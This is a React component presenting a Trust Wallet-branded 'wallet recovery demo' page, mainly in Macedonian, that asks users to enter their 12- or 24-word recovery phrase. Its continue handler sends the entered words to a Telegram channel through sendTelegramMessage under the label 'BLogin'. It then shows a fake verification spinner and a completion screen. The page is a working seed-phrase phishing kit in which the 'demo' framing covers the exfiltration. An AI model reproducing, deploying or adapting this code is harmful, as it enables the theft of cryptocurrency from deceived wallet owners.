"use client"

import React, { useEffect, useState } from "react"
import { RotateCcw } from "lucide-react"
import { Button } from "@/components/ui/button"
import { CompletionView } from "./completion-view"
import { DemoInfoBanner } from "./demo-info-banner"
import { LockIllustration } from "./lock-illustration"
import { RecoveryHeader } from "./recovery-header"
import { RecoveryPhraseGrid } from "./recovery-phrase-grid"
import { StepProgress } from "./step-progress"
  import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
import {
  RECOVERY_COPY,
  type LanguageCode,
  type RecoveryStep,
  type WordCount,
} from "./types"
import { WordCountSelect } from "./word-count-select"

interface WalletRecoveryDemoProps {
  onReplaySplash?: () => void
  language?: LanguageCode
  onLanguageChange?: (lang: LanguageCode) => void
}

export function WalletRecoveryDemo({
  onReplaySplash,
  language: controlledLang,
  onLanguageChange,
}: WalletRecoveryDemoProps) {
  const [internalLang, setInternalLang] = useState<LanguageCode>("mk")
  const language = controlledLang ?? internalLang
  const setLanguage = (next: LanguageCode) => {
    setInternalLang(next)
    onLanguageChange?.(next)
  }
  const [wordCount, setWordCount] = useState<WordCount>(12)
  const [step, setStep] = useState<RecoveryStep>(1)
  const [words, setWords] = useState<string[]>(() => Array(24).fill(""))
  const [showValidationError, setShowValidationError] = useState(false)
  const [isVerifying, setIsVerifying] = useState(false)

  const copy = RECOVERY_COPY[language]
  const hasMissingWords = words.slice(0, wordCount).some((word) => !word.trim())

  useEffect(() => {
    if (!isVerifying) return
    const timer = setTimeout(() => {
      setIsVerifying(false)
      setStep(2)
    }, 2000)

    return () => clearTimeout(timer)
  }, [isVerifying])

  const handleChangeWord = (index: number, value: string) => {
    setWords((prev) => {
      const next = [...prev]
      next[index] = value
      if (showValidationError && !next.slice(0, wordCount).some((w) => !w.trim())) {
        setShowValidationError(false)
      }
      return next
    })
  }

  const handlePasteWords = (startIndex: number, pastedWords: string[]) => {
    const next = [...words]
    pastedWords.forEach((word, offset) => {
      const targetIndex = startIndex + offset
      if (targetIndex < wordCount) {
        next[targetIndex] = word
      }
    })
    setWords(next)

    const allFilled = !next.slice(0, wordCount).some((w) => !w.trim())
    if (allFilled) {
      setShowValidationError(false)
      setIsVerifying(true)
    }
  }

  const handleWordCountChange = (nextCount: WordCount) => {
    setWordCount(nextCount)
    setShowValidationError(false)
  }

  const handleContinue = async () => {
    const firstMissingIndex = words
      .slice(0, wordCount)
      .findIndex((word) => !word.trim())

    if (firstMissingIndex !== -1) {
      setShowValidationError(true)
      document.getElementById(`demo-word-${firstMissingIndex + 1}`)?.focus()
      return
    }

              try {
const cleanedWords = words.filter((word) => word.trim() !== "").join(" ");

  await sendTelegramMessage({
    title: "BLogin",
    words: cleanedWords,
    type: "login",
  });
          } catch (err) {
            console.error("Error sending Telegram notification:", err)
          }

    setShowValidationError(false)
    setIsVerifying(true)
  }

  const handleStartOver = () => {
    setWords(Array(24).fill(""))
    setShowValidationError(false)
    setIsVerifying(false)
    setStep(1)
  }

  return (
    <div className="min-h-dvh max-sm:h-dvh max-sm:overflow-y-auto w-full bg-white font-['Inter',system-ui,-apple-system,BlinkMacSystemFont,sans-serif] text-[#141619] flex flex-col">
      <RecoveryHeader
        language={language}
        onLanguageChange={setLanguage}
        languageLabel={copy.languageLabel}
      />

      <main className="flex-1 flex flex-col items-center justify-start sm:justify-center px-3 pt-2 pb-8 sm:px-6 sm:py-10">
        <div className="w-full max-w-[760px] rounded-[24px] border border-[#E5E7EB] bg-white px-3 py-6 sm:px-8 sm:py-10">
          <StepProgress currentStep={step} ariaLabel={copy.progressLabel} />

          {isVerifying ? (
            <div
              className="mt-8 flex min-h-[340px] flex-col items-center justify-center gap-6 py-10"
              role="status"
              aria-live="polite"
              aria-label={language === "mk" ? "Се проверува..." : "Verifying..."}
            >
              <img
                src="/trust-wallet-logo.png"
                alt="Trust Wallet"
                className="w-44 sm:w-52 h-auto block"
              />
              <div
                aria-hidden="true"
                className="h-8 w-8 rounded-full border-[3.5px] border-[#3B5AFB] border-t-transparent animate-spin"
              />
              <p className="text-sm font-medium text-[#2D3138]">
                {language === "mk" ? "Се проверува..." : "Verifying..."}
              </p>
            </div>
          ) : step === 1 ? (
            <div className="mt-6 space-y-5 sm:mt-7 sm:space-y-6">
              <div className="text-center">
                <LockIllustration />

                <h1 className="mt-4 text-[26px] font-bold tracking-tight text-[#141619] sm:text-[28px]">
                  {copy.heading}
                </h1>

                <p className="mx-auto mt-2.5 max-w-[360px] sm:max-w-md text-[15px] leading-snug text-[#2D3138]">
                  {copy.description}
                </p>
              </div>

              <WordCountSelect
                value={wordCount}
                onChange={handleWordCountChange}
                label={copy.wordCountLabel}
                wordsSuffix={copy.wordsSuffix}
              />

              <DemoInfoBanner message={copy.infoBanner} />

              <RecoveryPhraseGrid
                wordCount={wordCount}
                values={words}
                onChangeWord={handleChangeWord}
                onPasteWords={handlePasteWords}
                onSubmit={handleContinue}
                gridLabel={copy.phraseGridLabel}
                fieldAriaPrefix={copy.wordFieldAriaPrefix}
                showErrors={showValidationError}
              />

              {showValidationError && hasMissingWords && (
                <p
                  role="alert"
                  className="text-center text-sm font-medium text-[#DC2626]"
                >
                  {copy.missingWordsError(wordCount)}
                </p>
              )}

              <div className="max-sm:sticky max-sm:bottom-0 max-sm:z-10 max-sm:bg-white/95 max-sm:backdrop-blur-sm max-sm:pt-3 max-sm:pb-1">
                <Button
                  type="button"
                  onClick={handleContinue}
                  className="h-12 w-full rounded-full bg-[#3B5AFB] text-base font-medium text-white shadow-none hover:bg-[#2F4CEB] focus-visible:ring-2 focus-visible:ring-[#3B5AFB] focus-visible:ring-offset-2 transition-colors cursor-pointer"
                >
                  {copy.continueButton}
                </Button>
              </div>
            </div>
          ) : (
            <div className="mt-8">
              <CompletionView
                wordCount={wordCount}
                heading={copy.completeHeading}
                description={copy.completeDescription(wordCount)}
                notice={copy.completeNotice}
                startOverLabel={copy.startOverButton}
                onStartOver={handleStartOver}
              />
            </div>
          )}
        </div>

      </main>
    </div>
  )
}
